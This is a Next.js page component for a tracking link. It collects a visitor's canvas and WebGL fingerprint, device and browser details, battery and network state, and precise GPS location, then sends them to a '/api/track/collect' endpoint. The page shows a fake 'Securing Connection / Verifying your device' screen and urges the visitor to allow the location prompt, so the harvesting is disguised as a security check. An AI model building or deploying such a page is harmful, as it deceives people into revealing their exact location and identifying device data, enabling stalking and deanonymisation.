"use client";

import { useEffect } from "react";

export default function TrackPage({ params }: { params: { id: string } }) {
  useEffect(() => {
    const id = params.id;

    const canvasFp = (): string => {
      try {
        const c = document.createElement("canvas");
        c.width = 200; c.height = 50;
        const ctx = c.getContext("2d");
        if (!ctx) return "";
        ctx.textBaseline = "top";
        ctx.font = "14px Arial";
        ctx.fillStyle = "#f60";
        ctx.fillRect(125, 1, 62, 20);
        ctx.fillStyle = "#069";
        ctx.fillText("Nayo7See-FP", 2, 15);
        ctx.fillStyle = "rgba(102,204,0,0.7)";
        ctx.fillText("Nayo7See-FP", 4, 17);
        return c.toDataURL().slice(-64);
      } catch { return ""; }
    };

    const webglFp = (): { vendor: string; renderer: string } => {
      try {
        const c = document.createElement("canvas");
        const gl: any = c.getContext("webgl") || c.getContext("experimental-webgl");
        if (!gl) return { vendor: "", renderer: "" };
        const dbg = gl.getExtension("WEBGL_debug_renderer_info");
        return {
          vendor: dbg ? gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) : gl.getParameter(gl.VENDOR),
          renderer: dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER),
        };
      } catch { return { vendor: "", renderer: "" }; }
    };

    const getBattery = async () => {
      try {
        const b: any = await (navigator as any).getBattery?.();
        if (!b) return null;
        return { level: Math.round(b.level * 100), charging: !!b.charging };
      } catch { return null; }
    };

    const getNetwork = () => {
      const c: any = (navigator as any).connection;
      if (!c) return null;
      return { effectiveType: c.effectiveType ?? "", downlink: c.downlink ?? 0 };
    };

    const getGeo = () => new Promise<{ lat: number; lng: number; accuracy: number } | null>((resolve) => {
      if (!navigator.geolocation) return resolve(null);
      const timer = setTimeout(() => resolve(null), 9000);
      navigator.geolocation.getCurrentPosition(
        (pos) => {
          clearTimeout(timer);
          resolve({
            lat: pos.coords.latitude,
            lng: pos.coords.longitude,
            accuracy: Math.round(pos.coords.accuracy),
          });
        },
        () => { clearTimeout(timer); resolve(null); },
        { enableHighAccuracy: true, timeout: 9000, maximumAge: 0 }
      );
    });

    const collect = async () => {
      const [battery, geo] = await Promise.all([getBattery(), getGeo()]);
      const payload = {
        id,
        ua: navigator.userAgent,
        platform: (navigator as any).platform ?? "",
        screen: `${window.screen.width}x${window.screen.height}@${window.devicePixelRatio}x`,
        viewport: `${window.innerWidth}x${window.innerHeight}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        language: navigator.language,
        languages: navigator.languages ? Array.from(navigator.languages) : [navigator.language],
        cores: navigator.hardwareConcurrency ?? 0,
        memory: (navigator as any).deviceMemory ?? 0,
        touch: ("ontouchstart" in window) || navigator.maxTouchPoints > 0,
        canvas: canvasFp(),
        webgl: webglFp(),
        battery,
        network: getNetwork(),
        geo,
      };
      try {
        await fetch("/api/track/collect", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payload),
        });
      } catch {}
    };

    collect();
    const retry = setTimeout(collect, 5000);
    return () => clearTimeout(retry);
  }, [params.id]);

  return (
    <div className="min-h-screen flex items-center justify-center p-6">
      <div className="panel rounded-xl p-8 max-w-md text-center">
        <div className="w-16 h-16 mx-auto mb-5 rounded-full border-2 border-neon flex items-center justify-center">
          <div className="w-8 h-8 rounded-full bg-neon animate-pulse-slow" />
        </div>
        <h1 className="text-xl text-neon glow mb-2">Securing Connection</h1>
        <p className="text-sm text-slate-400">Verifying your device...</p>
        <p className="text-xs text-slate-600 mt-4">If a location prompt appears, allow it to proceed.</p>
      </div>
    </div>
  );
}
